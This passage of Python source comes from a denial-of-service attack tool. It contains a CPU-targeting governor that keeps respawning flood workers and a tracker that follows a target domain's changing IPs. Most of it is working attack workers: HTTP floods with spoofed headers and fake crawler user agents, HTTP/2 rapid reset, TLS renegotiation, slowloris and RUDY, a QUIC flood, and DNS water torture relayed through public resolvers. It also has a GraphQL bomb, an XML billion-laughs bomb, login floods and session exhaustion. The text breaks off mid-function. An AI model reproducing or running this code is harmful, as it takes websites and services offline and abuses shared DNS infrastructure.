    signal.signal(signal.SIGINT,signal.SIG_IGN)
    global _mp_sent,_mp_bytes,_mp_drop,_mp_lat_sum,_mp_lat_cnt,_mp_lat_min,_mp_lat_max
    _mp_sent=mp_s;_mp_bytes=mp_b;_mp_drop=mp_d
    _mp_lat_sum=mp_ls;_mp_lat_cnt=mp_lc;_mp_lat_min=mp_lmin;_mp_lat_max=mp_lmax
    threads=[]
    for mode in modes:
        fn=_WORKER_MAP.get(mode)
        if fn is None: continue
        for _ in range(n_threads):
            t=threading.Thread(target=fn,args=(dst_ip,port,stop_ev),kwargs=kwargs,daemon=True)
            t.start(); threads.append(t)
    for t in threads: t.join()

# ══════════════════════════════════════════════════════════════════════════════
#  GOVERNOR
# ══════════════════════════════════════════════════════════════════════════════
class Governor:
    """
    v15 — PID controller governor.
    Replaces the simple step governor with a full Proportional-Integral-Derivative
    controller: Kp tracks the error, Ki integrates drift over time, Kd dampens
    overshoot. Result: faster ramp, zero oscillation, locks exactly on CPU target.
    Also adds:
      - Process watchdog: dead workers auto-respawn every 2 s
      - CPU affinity pinning: each worker pinned to a core (Linux only)
    """
    def __init__(self,modes,dst_ip,port,n_thr,kwargs,stop_ev,mp_args,
                 cpu_target=GOV_CPU_TARGET,interval=GOV_INTERVAL,
                 step=GOV_STEP,min_proc=GOV_MIN_PROC,max_proc=MAX_WORKERS,
                 kp=None,ki=None,kd=None):
        self._modes=modes; self._dst_ip=dst_ip; self._port=port
        self._n_thr=n_thr; self._kwargs=kwargs; self._stop_ev=stop_ev
        self._mp_args=mp_args; self._cpu_target=cpu_target
        self._interval=interval; self._step=step
        self._min_proc=min_proc; self._max_proc=max_proc
        self._procs=[]; self._lock=threading.Lock()
        self._gov_stop=threading.Event()
        # PID state
        self._kp=kp if kp is not None else GOV_KP
        self._ki=ki if ki is not None else GOV_KI
        self._kd=kd if kd is not None else GOV_KD
        self._integral=0.0; self._prev_error=0.0
        # affinity
        self._n_cores=os.cpu_count() or 1; self._core_idx=0
        # threads
        self._thr=threading.Thread(target=self._loop,daemon=True,name="PID-Governor")
        self._watchdog_thr=threading.Thread(target=self._watchdog,daemon=True,name="Watchdog")

    def start(self):
        self._thr.start()
        self._watchdog_thr.start()

    def stop(self): self._gov_stop.set()

    def proc_count(self):
        with self._lock:
            self._procs=[p for p in self._procs if p.is_alive()]
            return len(self._procs)

    @staticmethod
    def _cpu()->float:
        if _PSUTIL:
            try: return psutil.cpu_percent(interval=None)
            except: pass
        try:
            with open("/proc/stat") as f:
                vals=list(map(int,f.readline().split()[1:]))
            idle=vals[3]; total=sum(vals)
            prev=getattr(Governor._cpu,"_prev",(idle,total))
            Governor._cpu._prev=(idle,total)
            dt=total-prev[1]; di=idle-prev[0]
            return 100.0*(1-di/max(dt,1))
        except: return 0.0

    def _pin_affinity(self,proc):
        """Pin process to next core round-robin (Linux only)."""
        try:
            if hasattr(os,"sched_setaffinity"):
                core=self._core_idx % self._n_cores
                os.sched_setaffinity(proc.pid,{core})
                self._core_idx+=1
        except Exception: pass

    def _spawn(self):
        p=multiprocessing.Process(target=_proc_entry,
            args=(self._modes,self._dst_ip,self._port,self._n_thr,
                  self._kwargs,self._stop_ev,*self._mp_args),daemon=True)
        p.start()
        self._pin_affinity(p)
        with self._lock: self._procs.append(p)

    def _kill(self):
        with self._lock:
            self._procs=[p for p in self._procs if p.is_alive()]
            if len(self._procs)>self._min_proc:
                v=self._procs.pop(); v.kill()

    def _watchdog(self):
        """Respawn dead flood processes every 2 s automatically."""
        while not self._gov_stop.is_set() and not self._stop_ev.is_set():
            self._gov_stop.wait(2.0)
            if self._gov_stop.is_set(): break
            with self._lock:
                dead=[p for p in self._procs if not p.is_alive()]
            for _ in dead:
                if not self._stop_ev.is_set():
                    self._spawn()
            if dead:
                _log(f"[WATCHDOG] Respawned {len(dead)} dead worker(s) → {self.proc_count()} total",ORANGE_HI)

    def _loop(self):
        """PID control loop."""
        if _PSUTIL: psutil.cpu_percent(interval=None)
        time.sleep(self._interval)
        while not self._gov_stop.is_set() and not self._stop_ev.is_set():
            cpu=self._cpu(); pc=self.proc_count()
            # PID error: positive = below target (need more procs)
            error=self._cpu_target-cpu
            self._integral=max(-50.0,min(50.0,self._integral+error*self._interval))
            derivative=(error-self._prev_error)/max(self._interval,0.001)
            output=self._kp*error+self._ki*self._integral+self._kd*derivative
            self._prev_error=error
            # translate PID output → spawn/kill count
            delta=int(round(output/10.0))   # scale: output 10 → 1 proc change
            if delta>0 and pc<self._max_proc:
                n=min(delta,self._max_proc-pc,8)   # cap burst at 8
                for _ in range(n): self._spawn()
                _log(f"[PID] CPU {cpu:.1f}% err={error:+.1f} I={self._integral:.1f} → +{n} procs ({self.proc_count()} total)",CYAN)
            elif delta<0 and pc>self._min_proc:
                n=min(-delta,pc-self._min_proc,4)
                for _ in range(n): self._kill()
                _log(f"[PID] CPU {cpu:.1f}% err={error:+.1f} → -{n} procs ({self.proc_count()} total)",YELLOW)
            self._gov_stop.wait(self._interval)

# ══════════════════════════════════════════════════════════════════════════════
#  DOMAIN TRACKER  (v12 — replaces DomainWatcher)
#  Live multi-IP resolver — workers follow DNS rotation in real time
# ══════════════════════════════════════════════════════════════════════════════
class DomainTracker:
    """
    Live multi-IP domain resolver.
    Background thread re-resolves every `interval` seconds using getaddrinfo
    so workers always connect to the current live IP(s).
    Workers call .ip()       → round-robin current IPs
    Workers use .host_header → always domain string, never IP
    .current_ip() shim for backward compat with old DomainWatcher callers.
    """
    def __init__(self,domain,port=80,interval=5.0,on_change=None):
        self.domain=domain; self.port=port
        self._interval=interval; self._on_change=on_change
        self._ips=[]; self._lock=threading.Lock()
        self._stop=threading.Event(); self._rr=0; self._prev_set=set()
        self._resolve_now()
        if not self._ips:
            # fallback: try gethostbyname
            try:
                ip=socket.gethostbyname(domain)
                with self._lock: self._ips=[ip]
            except: pass
        if not self._ips: self._ips=[domain]
        self._prev_set=set(self._ips)
        self._thr=threading.Thread(target=self._loop,daemon=True,name=f"DT-{domain}")
        self._thr.start()

    def _resolve_now(self):
        try:
            results=socket.getaddrinfo(self.domain,self.port,socket.AF_UNSPEC,socket.SOCK_STREAM)
            new_ips=list({r[4][0] for r in results})
            if new_ips:
                with self._lock: self._ips=new_ips
                new_set=set(new_ips)
                if new_set!=self._prev_set:
                    added=new_set-self._prev_set; removed=self._prev_set-new_set
                    self._prev_set=new_set
                    _log(f"[TRACKER] {self.domain} now {new_ips}  +{list(added)}  -{list(removed)}",ORANGE_HI)
                    if self._on_change:
                        try: self._on_change(new_ips[0] if new_ips else self.domain)
                        except: pass
        except Exception: pass

    def _loop(self):
        while not self._stop.is_set():
            self._stop.wait(self._interval)
            if not self._stop.is_set(): self._resolve_now()

    def stop(self): self._stop.set()
    def start(self): pass  # auto-starts in __init__; shim for old callers

    def ip(self)->str:
        with self._lock:
            if not self._ips: return self.domain
            ip=self._ips[self._rr%len(self._ips)]; self._rr+=1; return ip

    def all_ips(self)->list:
        with self._lock: return list(self._ips)

    # backward-compat shim
    def current_ip(self)->str: return self.ip()

    @property
    def host_header(self)->bytes: return self.domain.encode()

# keep alias so old code using DomainWatcher still works
DomainWatcher = DomainTracker


# ══════════════════════════════════════════════════════════════════════════════
#  BYPASS L7 ATTACK WORKERS  (v12 new)
# ══════════════════════════════════════════════════════════════════════════════
_FAKE_UAS_BYPASS=[
    b"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36",
    b"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Version/17.5 Safari/605.1.15",
    b"Mozilla/5.0 (Linux; Android 14; Pixel 9 Pro) AppleWebKit/537.36 Chrome/126.0.0.0 Mobile Safari/537.36",
    b"Mozilla/5.0 (iPhone; CPU iPhone OS 17_5_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
    b"Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
    b"python-httpx/0.27.0",b"axios/1.7.2",b"Go-http-client/2.0",b"curl/8.9.1",
    b"Googlebot/2.1 (+http://www.google.com/bot.html)",
    b"Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    b"AhrefsBot/7.0; +http://ahrefs.com/robot/",
    b"facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)",
]
_BYPASS_PATHS=[
    b"/",b"/index.php",b"/index.html",b"/api/v1/status",b"/api/v2/data",
    b"/graphql",b"/login",b"/search",b"/wp-admin/",b"/admin",b"/api/users",
    b"/api/auth/token",b"/api/v3/feed",b"/.well-known/security.txt",
    b"/sitemap.xml",b"/robots.txt",b"/api/health",b"/api/ping",
    b"/api/v1/products",b"/wp-json/wp/v2/posts",b"/api/v2/search",
]

def _byp_tls_ctx():
    ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    try: ctx.set_ciphers("ALL:@SECLEVEL=0")
    except: pass
    return ctx

def _bypass_http_loop(tracker,port,stop):
    n=0
    while not stop.is_set():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET,socket.SO_SNDBUF,8*1024*1024)
            s.settimeout(4.0); s.connect((tracker.ip(),port))
            hh=tracker.host_header
            for _ in range(48):
                if stop.is_set(): break
                ua=random.choice(_FAKE_UAS_BYPASS); path=random.choice(_BYPASS_PATHS)
                cb=os.urandom(12).hex().encode(); ts=str(int(time.time()*1000)).encode()
                xf=f"{random.randint(1,254)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}".encode()
                if random.random()<0.4:
                    body=os.urandom(random.randint(512,8192))
                    req=(b"POST "+path+b"?_cb="+cb+b" HTTP/1.1\r\nHost: "+hh+b"\r\nUser-Agent: "+ua+
                         b"\r\nContent-Type: application/json\r\nContent-Length: "+str(len(body)).encode()+
                         b"\r\nCache-Control: no-cache,no-store\r\nX-Forwarded-For: "+xf+
                         b"\r\nX-Request-ID: "+os.urandom(16).hex().encode()+b"\r\nConnection: keep-alive\r\n\r\n"+body)
                else:
                    req=(b"GET "+path+b"?_="+ts+b"&r="+cb+b" HTTP/1.1\r\nHost: "+hh+b"\r\nUser-Agent: "+ua+
                         b"\r\nCache-Control: no-cache,no-store\r\nX-Forwarded-For: "+xf+
                         b"\r\nX-Request-ID: "+os.urandom(16).hex().encode()+b"\r\nConnection: keep-alive\r\n\r\n")
                s.sendall(req); _inc(s=1,b=len(req))
        except OSError: _inc(d=1)
        finally:
            try: s.close()
            except: pass
        n+=1
        if n>=512: _flush(); n=0
    _flush()

def _bypass_tls_loop(tracker,port,stop):
    ctx=_byp_tls_ctx(); n=0
    while not stop.is_set():
        raw=None
        try:
            raw=socket.socket(socket.AF_INET,socket.SOCK_STREAM); raw.settimeout(5.0)
            raw.connect((tracker.ip(),port))
            tls=ctx.wrap_socket(raw,server_hostname=tracker.domain)
            ua=random.choice(_FAKE_UAS_BYPASS); cb=os.urandom(10).hex().encode()
            req=(b"GET /?_tls="+cb+b" HTTP/1.1\r\nHost: "+tracker.host_header+b"\r\nUser-Agent: "+ua+b"\r\nAccept: */*\r\nCache-Control: no-cache\r\nConnection: close\r\n\r\n")
            tls.sendall(req); _inc(s=1,b=len(req))
        except OSError: _inc(d=1)
        finally:
            if raw:
                try: raw.close()
                except: pass
        n+=1
        if n>=512: _flush(); n=0
    _flush()

def _bypass_h2_rapid_reset(tracker,port,stop):
    H2P=b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
    def h2f(ft,fl,sid,pl):
        ln=len(pl); return struct.pack("!I",(ln<<8)|ft)[1:]+struct.pack("!BI",fl,sid&0x7FFFFFFF)+pl
    def settings():
        return h2f(0x4,0,0,struct.pack("!HI",0x1,4096)+struct.pack("!HI",0x3,100)+struct.pack("!HI",0x4,1<<24))
    def wupd(sid,inc): return h2f(0x8,0,sid,struct.pack("!I",inc&0x7FFFFFFF))
    def hdrs(sid,sni,ua):
        def hl(n,v): return b'\x00'+bytes([len(n)])+n+bytes([len(v)])+v
        hpack=(b'\x82\x87\x84'+hl(b':authority',sni.encode())+hl(b'user-agent',ua)+
               hl(b'accept',b'*/*')+hl(b'cache-control',b'no-cache')+hl(b'x-request-id',os.urandom(16).hex().encode()))
        return h2f(0x1,0x4,sid,hpack)
    def rst(sid): return h2f(0x3,0,sid,struct.pack("!I",0x8))
    def ping(): return h2f(0x6,0,0,os.urandom(8))
    ctx=_byp_tls_ctx()
    try: ctx.set_alpn_protocols(["h2","http/1.1"])
    except: pass
    n=0
    while not stop.is_set():
        raw=None
        try:
            raw=socket.create_connection((tracker.ip(),port),timeout=5.0)
            sock=ctx.wrap_socket(raw,server_hostname=tracker.domain); sock.settimeout(5.0)
            ua=random.choice(_FAKE_UAS_BYPASS)
            sock.sendall(H2P+settings()+wupd(0,0x7FFFFFFF))
            sid=1
            for i in range(400):
                if stop.is_set(): break
                sock.sendall(hdrs(sid,tracker.domain,ua)+rst(sid)); _inc(s=1,b=60)
                sid+=2
                if sid>0x7FFFFFF0: sid=1
                if i%40==0:
                    try: sock.sendall(ping())
                    except: break
            n+=1
            if n>=64: _flush(); n=0
        except Exception: _inc(d=1)
        finally:
            if raw:
                try: raw.close()
                except: pass
    _flush()

def _bypass_tls_reneg(tracker,port,stop):
    ctx=_byp_tls_ctx(); n=0
    while not stop.is_set():
        raw=None
        try:
            raw=socket.socket(socket.AF_INET,socket.SOCK_STREAM); raw.settimeout(5.0)
            raw.connect((tracker.ip(),port))
            tls=ctx.wrap_socket(raw,server_hostname=tracker.domain)
            ua=random.choice(_FAKE_UAS_BYPASS)
            req=(b"GET / HTTP/1.1\r\nHost: "+tracker.host_header+b"\r\nUser-Agent: "+ua+b"\r\nConnection: keep-alive\r\n\r\n")
            tls.sendall(req); _inc(s=1,b=len(req))
            for _ in range(8):
                if stop.is_set(): break
                try: tls.do_handshake(); _inc(s=1,b=5)
                except: break
        except OSError: _inc(d=1)
        finally:
            if raw:
                try: raw.close()
                except: pass
        n+=1
        if n>=128: _flush(); n=0
    _flush()

def _bypass_http_pipeline(tracker,port,stop):
    n=0
    while not stop.is_set():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET,socket.SO_SNDBUF,16*1024*1024)
            s.settimeout(5.0); s.connect((tracker.ip(),port))
            ua=random.choice(_FAKE_UAS_BYPASS); hh=tracker.host_header
            pipeline=b""
            for i in range(256):
                path=random.choice(_BYPASS_PATHS); cb=os.urandom(6).hex().encode()
                pipeline+=(b"GET "+path+b"?p="+cb+b" HTTP/1.1\r\nHost: "+hh+b"\r\nUser-Agent: "+ua+
                           b"\r\nAccept: */*\r\nCache-Control: no-cache\r\nConnection: "+
                           (b"keep-alive" if i<255 else b"close")+b"\r\n\r\n")
            s.sendall(pipeline); _inc(s=256,b=len(pipeline))
        except OSError: _inc(d=1)
        finally:
            try: s.close()
            except: pass
        n+=1
        if n>=128: _flush(); n=0
    _flush()

def _bypass_slowloris(tracker,port,stop,max_socks=300):
    socks=[]
    def _open():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.settimeout(5.0)
            s.connect((tracker.ip(),port))
            ua=random.choice(_FAKE_UAS_BYPASS); hh=tracker.host_header
            xf=f"{random.randint(1,254)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}".encode()
            partial=(b"GET /?"+os.urandom(8).hex().encode()+b" HTTP/1.1\r\nHost: "+hh+b"\r\nUser-Agent: "+ua+
                     b"\r\nX-Forwarded-For: "+xf+b"\r\nX-Session: "+os.urandom(8).hex().encode())
            s.sendall(partial); _inc(s=1,b=len(partial)); return s
        except OSError: _inc(d=1); return None
    while len(socks)<max_socks and not stop.is_set():
        s=_open()
        if s: socks.append(s)
    n=0
    while not stop.is_set():
        dead=[]
        for i,s in enumerate(socks):
            if stop.is_set(): break
            try:
                keep=b"X-"+os.urandom(2).hex().encode()+b": "+os.urandom(6).hex().encode()+b"\r\n"
                s.sendall(keep); _inc(b=len(keep))
            except OSError: dead.append(i)
        for i in reversed(dead):
            try: socks[i].close()
            except: pass
            socks.pop(i)
        while len(socks)<max_socks and not stop.is_set():
            s=_open()
            if s: socks.append(s)
        n+=1
        if n>=32: _flush(); n=0
        stop.wait(10.0)
    for s in socks:
        try: s.close()
        except: pass
    _flush()

def _bypass_rudy(tracker,port,stop,max_socks=200):
    socks=[]
    def _open():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.settimeout(5.0)
            s.connect((tracker.ip(),port))
            ua=random.choice(_FAKE_UAS_BYPASS); path=random.choice(_BYPASS_PATHS); hh=tracker.host_header
            hdrs=(b"POST "+path+b" HTTP/1.1\r\nHost: "+hh+b"\r\nUser-Agent: "+ua+
                  b"\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 10000000\r\n"+
                  b"Accept: */*\r\nConnection: keep-alive\r\n\r\ndata="+os.urandom(4).hex().encode())
            s.sendall(hdrs); _inc(s=1,b=len(hdrs)); s.settimeout(15.0); return s
        except OSError: _inc(d=1); return None
    for _ in range(max_socks):
        if stop.is_set(): break
        s=_open()
        if s: socks.append(s)
    n=0
    while not stop.is_set():
        dead=[]
        for i,s in enumerate(socks):
            try: s.sendall(os.urandom(1)); _inc(b=1)
            except OSError: dead.append(i)
        for i in reversed(dead):
            try: socks[i].close()
            except: pass
            socks.pop(i)
        while len(socks)<max_socks and not stop.is_set():
            s=_open()
            if s: socks.append(s)
        n+=1
        if n>=32: _flush(); n=0
        stop.wait(10.0)
    for s in socks:
        try: s.close()
        except: pass
    _flush()

def _bypass_quic_flood(tracker,port,stop):
    quic_port=443 if port in(80,443) else port
    def _quic_pkt():
        dcid=os.urandom(random.randint(8,20)); scid=os.urandom(random.randint(8,20))
        hdr=(bytes([0xC0])+b'\x00\x00\x00\x01'+bytes([len(dcid)])+dcid+bytes([len(scid)])+scid+b'\x00')
        return hdr+os.urandom(random.randint(1162,1200))
    socks=[socket.socket(socket.AF_INET,socket.SOCK_DGRAM) for _ in range(8)]
    for s in socks: s.setblocking(False)
    idx=0; n=0
    try:
        while not stop.is_set():
            try:
                socks[idx%8].sendto(_quic_pkt(),(tracker.ip(),quic_port)); _inc(s=1,b=1200)
            except(BlockingIOError,OSError): _inc(d=1)
            idx+=1; n+=1
            if n>=1024: _flush(); n=0
    finally:
        _flush()
        for s in socks:
            try: s.close()
            except: pass


def _bypass_dns_water_torture(tracker,port,stop):
    """DNS Water Torture — random subdomain NX flood exhausts resolver cache."""
    chars="abcdefghijklmnopqrstuvwxyz0123456789"
    n=0
    while not stop.is_set():
        try:
            sub="".join(random.choices(chars,k=random.randint(8,32)))
            fqdn=f"{sub}.{tracker.domain}"
            # DNS query packet
            txid=random.randint(0,65535)
            lbl=fqdn.encode()
            q=struct.pack("!HHHHHH",txid,0x0100,1,0,0,0)
            for part in lbl.split(b"."):
                q+=bytes([len(part)])+part
            q+=b"\x00"+struct.pack("!HH",1,1)  # QTYPE A, QCLASS IN
            s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
            # send to multiple public resolvers — they then hammer authoritative
            for ns in["8.8.8.8","8.8.4.4","1.1.1.1","1.0.0.1","9.9.9.9","208.67.222.222"]:
                try: s.sendto(q,(ns,53)); _inc(s=1,b=len(q))
                except: pass
            s.close()
        except Exception: _inc(d=1)
        n+=1
        if n>=512: _flush(); n=0
    _flush()

def _bypass_graphql_bomb(tracker,port,stop):
    """GraphQL complexity bomb — deeply nested query that exponentially costs server CPU."""
    n=0
    # deeply nested GraphQL query — forces resolver to walk entire schema depth
    NESTED="user{id name email posts{id title comments{id body author{id name email posts{id title comments{id body}}}}}}"
    while not stop.is_set():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.settimeout(5.0); s.connect((tracker.ip(),port))
            ua=random.choice(_FAKE_UAS_BYPASS); hh=tracker.host_header
            # vary depth and field selection per request to evade complexity caches
            depth=random.randint(3,8)
            inner=NESTED
            for _ in range(depth): inner=f"node{{id related{{{inner}}}}}"
            query=f'{{"query":"{{ {inner} }}","variables":{{}}}}'.encode()
            req=(b"POST /graphql HTTP/1.1\r\nHost: "+hh+b"\r\nUser-Agent: "+ua+
                 b"\r\nContent-Type: application/json\r\nContent-Length: "+str(len(query)).encode()+
                 b"\r\nAccept: application/json\r\nCache-Control: no-cache\r\n\r\n"+query)
            for _ in range(16):
                if stop.is_set(): break
                s.sendall(req); _inc(s=1,b=len(req))
        except OSError: _inc(d=1)
        finally:
            try: s.close()
            except: pass
        n+=1
        if n>=256: _flush(); n=0
    _flush()

def _bypass_websocket_hold(tracker,port,stop,max_socks=200):
    """WebSocket connection hold — open WS connections, send pings, hold server memory."""
    socks=[]
    def _open():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.settimeout(5.0)
            s.connect((tracker.ip(),port))
            key=hashlib.b64encode(os.urandom(16)).decode()
            hh=tracker.host_header; ua=random.choice(_FAKE_UAS_BYPASS)
            hs=(f"GET /ws HTTP/1.1\r\nHost: {hh.decode()}\r\nUpgrade: websocket\r\n"
                f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\n"
                f"Sec-WebSocket-Version: 13\r\nUser-Agent: {ua.decode()}\r\n\r\n").encode()
            s.sendall(hs); _inc(s=1,b=len(hs))
            s.settimeout(2.0)
            try: s.recv(512)  # read upgrade response
            except: pass
            return s
        except OSError: _inc(d=1); return None
    while len(socks)<max_socks and not stop.is_set():
        s=_open()
        if s: socks.append(s)
    n=0
    while not stop.is_set():
        dead=[]
        for i,s in enumerate(socks):
            try:
                # send masked WS ping frame
                pl=os.urandom(random.randint(4,64)); mask=os.urandom(4)
                masked=bytes(pl[j]^mask[j%4] for j in range(len(pl)))
                frame=bytes([0x89,0x80|len(pl)])+mask+masked
                s.sendall(frame); _inc(s=1,b=len(frame))
            except OSError: dead.append(i)
        for i in reversed(dead):
            try: socks[i].close()
            except: pass
            socks.pop(i)
        while len(socks)<max_socks and not stop.is_set():
            s=_open()
            if s: socks.append(s)
        n+=1
        if n>=32: _flush(); n=0
        stop.wait(5.0)
    for s in socks:
        try: s.close()
        except: pass
    _flush()

def _bypass_http_range_flood(tracker,port,stop):
    """HTTP Range request flood — forces server to seek+read specific byte ranges."""
    n=0
    while not stop.is_set():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET,socket.SO_SNDBUF,8*1024*1024)
            s.settimeout(4.0); s.connect((tracker.ip(),port))
            hh=tracker.host_header; ua=random.choice(_FAKE_UAS_BYPASS)
            path=random.choice(_BYPASS_PATHS)
            for _ in range(32):
                if stop.is_set(): break
                # random byte range — forces random disk seeks on origin
                lo=random.randint(0,1048576); hi=lo+random.randint(1,65536)
                req=(b"GET "+path+b" HTTP/1.1\r\nHost: "+hh+b"\r\nUser-Agent: "+ua+
                     b"\r\nRange: bytes="+str(lo).encode()+b"-"+str(hi).encode()+
                     b"\r\nAccept: */*\r\nCache-Control: no-cache\r\n"
                     b"If-None-Match: \""+os.urandom(8).hex().encode()+b"\"\r\n"
                     b"Connection: keep-alive\r\n\r\n")
                s.sendall(req); _inc(s=1,b=len(req))
        except OSError: _inc(d=1)
        finally:
            try: s.close()
            except: pass
        n+=1
        if n>=512: _flush(); n=0
    _flush()

def _bypass_multipart_slow(tracker,port,stop,max_socks=150):
    """Slow multipart upload — claims large file upload, drips bytes, locks upload handlers."""
    socks=[]
    def _open():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.settimeout(5.0)
            s.connect((tracker.ip(),port))
            boundary=os.urandom(16).hex()
            hh=tracker.host_header; ua=random.choice(_FAKE_UAS_BYPASS)
            path=random.choice([b"/upload",b"/api/upload",b"/api/v1/upload",b"/api/files"])
            hdrs=(b"POST "+path+b" HTTP/1.1\r\nHost: "+hh+b"\r\nUser-Agent: "+ua+
                  b"\r\nContent-Type: multipart/form-data; boundary="+boundary.encode()+
                  b"\r\nContent-Length: 104857600\r\n"  # claim 100MB
                  b"Accept: */*\r\nConnection: keep-alive\r\n\r\n"
                  b"--"+boundary.encode()+b"\r\n"
                  b"Content-Disposition: form-data; name=\"file\"; filename=\"data.bin\"\r\n"
                  b"Content-Type: application/octet-stream\r\n\r\n")
            s.sendall(hdrs); _inc(s=1,b=len(hdrs))
            s.settimeout(20.0); return s
        except OSError: _inc(d=1); return None
    for _ in range(max_socks):
        if stop.is_set(): break
        s=_open()
        if s: socks.append(s)
    n=0
    while not stop.is_set():
        dead=[]
        for i,s in enumerate(socks):
            try: s.sendall(os.urandom(random.randint(1,32))); _inc(b=1)
            except OSError: dead.append(i)
        for i in reversed(dead):
            try: socks[i].close()
            except: pass
            socks.pop(i)
        while len(socks)<max_socks and not stop.is_set():
            sv=_open()
            if sv: socks.append(sv)
        n+=1
        if n>=32: _flush(); n=0
        stop.wait(8.0)
    for s in socks:
        try: s.close()
        except: pass
    _flush()

def _bypass_xml_bomb(tracker,port,stop):
    """XML bomb (Billion Laughs variant) — sends exponentially expanding XML to parser."""
    XML_BOMB=(b'<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol">'
              b'<!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">'
              b'<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">'
              b'<!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">'
              b'<!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">'
              b'<!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">'
              b'<!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">'
              b'<!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">'
              b'<!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">]>'
              b'<lolz>&lol9;</lolz>')
    n=0
    while not stop.is_set():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.settimeout(5.0); s.connect((tracker.ip(),port))
            hh=tracker.host_header; ua=random.choice(_FAKE_UAS_BYPASS)
            # target XML-accepting endpoints
            for ep in [b"/api/xml",b"/xmlrpc.php",b"/api/v1/import",b"/api/data",b"/soap"]:
                if stop.is_set(): break
                req=(b"POST "+ep+b" HTTP/1.1\r\nHost: "+hh+b"\r\nUser-Agent: "+ua+
                     b"\r\nContent-Type: application/xml\r\nContent-Length: "+str(len(XML_BOMB)).encode()+
                     b"\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n"+XML_BOMB)
                s.sendall(req); _inc(s=1,b=len(req))
        except OSError: _inc(d=1)
        finally:
            try: s.close()
            except: pass
        n+=1
        if n>=128: _flush(); n=0
    _flush()

def _bypass_auth_flood(tracker,port,stop):
    """Auth endpoint flood — hammers login/register/reset with random credentials."""
    ENDPOINTS=[b"/login",b"/api/auth/login",b"/api/v1/auth",b"/wp-login.php",
               b"/api/users/login",b"/auth/token",b"/oauth/token",b"/api/login",
               b"/signin",b"/api/signin",b"/account/login",b"/user/login"]
    USERNAMES=[b"admin",b"root",b"user",b"test",b"support",b"info",b"webmaster"]
    n=0
    while not stop.is_set():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET,socket.SO_SNDBUF,8*1024*1024)
            s.settimeout(4.0); s.connect((tracker.ip(),port))
            hh=tracker.host_header; ua=random.choice(_FAKE_UAS_BYPASS)
            for _ in range(24):
                if stop.is_set(): break
                ep=random.choice(ENDPOINTS)
                usr=random.choice(USERNAMES)+os.urandom(4).hex().encode()
                pwd=os.urandom(12).hex().encode()
                body=(b'{"username":"'+usr+b'","password":"'+pwd+
                      b'","email":"'+usr+b'@'+os.urandom(4).hex().encode()+b'.com"}')
                req=(b"POST "+ep+b" HTTP/1.1\r\nHost: "+hh+b"\r\nUser-Agent: "+ua+
                     b"\r\nContent-Type: application/json\r\nContent-Length: "+str(len(body)).encode()+
                     b"\r\nAccept: application/json\r\nCache-Control: no-cache\r\n"
                     b"X-Forwarded-For: "+f"{random.randint(1,254)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}".encode()+
                     b"\r\nX-Real-IP: "+f"{random.randint(1,254)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}".encode()+
                     b"\r\nConnection: keep-alive\r\n\r\n"+body)
                s.sendall(req); _inc(s=1,b=len(req))
        except OSError: _inc(d=1)
        finally:
            try: s.close()
            except: pass
        n+=1
        if n>=512: _flush(); n=0
    _flush()

def _bypass_session_exhaust(tracker,port,stop):
    """Session table exhaustion — creates unique sessions to overflow server session store."""
    n=0
    while not stop.is_set():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET,socket.SO_SNDBUF,8*1024*1024)
            s.settimeout(4.0); s.connect((tracker.ip(),port))
            hh=tracker.host_header
            for _ in range(32):
                if stop.is_set(): break
                ua=random.choice(_FAKE_UAS_BYPASS)
                # unique session cookie per request — forces new session allocation
                fake_sess=os.urandom(32).hex()
                fake_csrf=os.urandom(16).hex()
                path=random.choice(_BYPASS_PATHS)
